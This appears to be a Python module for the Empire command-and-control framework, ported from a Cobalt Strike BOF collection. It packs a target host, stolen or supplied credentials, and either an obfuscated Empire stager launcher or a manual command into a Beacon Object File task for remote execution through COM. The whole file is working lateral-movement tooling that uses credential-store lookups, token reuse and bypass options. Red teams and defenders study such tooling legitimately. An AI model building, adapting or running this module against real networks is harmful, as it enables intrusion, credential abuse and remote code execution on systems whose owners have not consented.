# Ported from Yaxser/CobaltStrike-BOF
#   https://github.com/Yaxser/CobaltStrike-BOF
#   Pinned SHA 8a2b2f02d245d99306a2e15de9d520ef143883ff

import base64

from empire.server.core.db.base import SessionLocal
from empire.server.core.exceptions import ModuleValidationException
from empire.server.core.module_context import ModuleContext
from empire.server.core.module_models import ModuleResult
from empire.server.utils.bof_packer import process_arguments

# System PowerShell directory (single trailing backslash). Prefixed onto a
# launcher string that begins with "powershell", matching invoke_wmi. Not a raw
# string: a raw string cannot end in an odd number of backslashes.
POWERSHELL_DIR = "C:\\Windows\\System32\\WindowsPowershell\\v1.0\\"


def _resolve_payload(main_menu, params) -> str | None:
    mode = params.get("Payload", "Empire")
    if mode == "Manual":
        return None
    if mode == "Empire":
        listener = params.get("Listener", "")
        launcher = main_menu.stagergenv2.generate_launcher(
            listener_name=listener,
            language=params.get("Language", "powershell"),
            encode=True,
            obfuscate=str(params.get("Obfuscate", False)).lower() == "true",
            obfuscation_command=params.get("ObfuscateCommand", ""),
            user_agent=params.get("UserAgent", "default"),
            proxy=params.get("Proxy", "default"),
            proxy_creds=params.get("ProxyCreds", "default"),
            bypasses=params.get("Bypasses", ""),
        )
        if not launcher:
            raise ModuleValidationException(f"Invalid listener: {listener}")
        return launcher
    raise ModuleValidationException(f"Unknown Payload mode: {mode}")


def _resolve_credentials(main_menu, params) -> tuple[str, str, str, int]:
    """Map the Credentials toggle to (domain, username, password, is_current).

    CurrentToken -> run as the current beacon token; is_current=0 so the BOF
                    leaves the COAUTHIDENTITY empty and COM falls back to the
                    caller's context.
    Manual       -> explicit Domain/Username/Password; is_current=1.
    CredID       -> pull domain/username/password from the credential store;
                    is_current=1. Empty or unknown CredID yields empty strings
                    (Empire core enforces ``required`` at task time, so this
                    only happens in pack-generation tests).
    """
    mode = params.get("Credentials", "CurrentToken")
    if mode == "Manual":
        return (
            params.get("Domain", ""),
            params.get("Username", ""),
            params.get("Password", ""),
            1,
        )
    if mode == "CredID":
        cred_id = params.get("CredID", "")
        if cred_id:
            with SessionLocal() as db:
                cred = main_menu.credentialsv2.get_by_id(db, cred_id)
            if cred:
                return (
                    cred.domain or "",
                    cred.username or "",
                    cred.password or "",
                    1,
                )
        return "", "", "", 1
    # CurrentToken, and any unknown mode (defensive): empty identity, current token.
    return "", "", "", 0


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        main_menu = context.main_menu
        module = context.module

        arch = params.get("Architecture", "x64")
        bof_file = module.bof.x86 if arch == "x86" else module.bof.x64
        bof_data = base64.b64encode(context.read_source_bytes(bof_file)).decode()

        target = params.get("Target", "")

        launcher = _resolve_payload(main_menu, params)
        if launcher is not None:
            language = params.get("Language", "powershell")
            if language == "powershell":
                first, _, rest = launcher.partition(" ")
                command = POWERSHELL_DIR + first
                parameters = rest
            else:
                command = launcher
                parameters = ""
        else:
            command = params.get("Command", "")
            parameters = params.get("Parameters", "")

        domain, username, password, is_current = _resolve_credentials(main_menu, params)

        # BOF arg order: Target, Domain, Username, Password, Command, Parameters,
        # IsCurrent. format_string 'ZZZZZZi' = 6 wide (UTF-16LE) strings + 1 int.
        hex_data = process_arguments(
            module.bof.format_string,
            [target, domain, username, password, command, parameters, is_current],
        )

        output = main_menu.modulesv2.format_bof_output(
            bof_data_b64=bof_data,
            hex_data=hex_data,
            agent_language=context.agent_language,
            obfuscate=context.obfuscate,
            entry_point=module.bof.entry_point or "go",
        )
        if isinstance(output, ModuleResult):
            return output
        return ModuleResult(data=output)
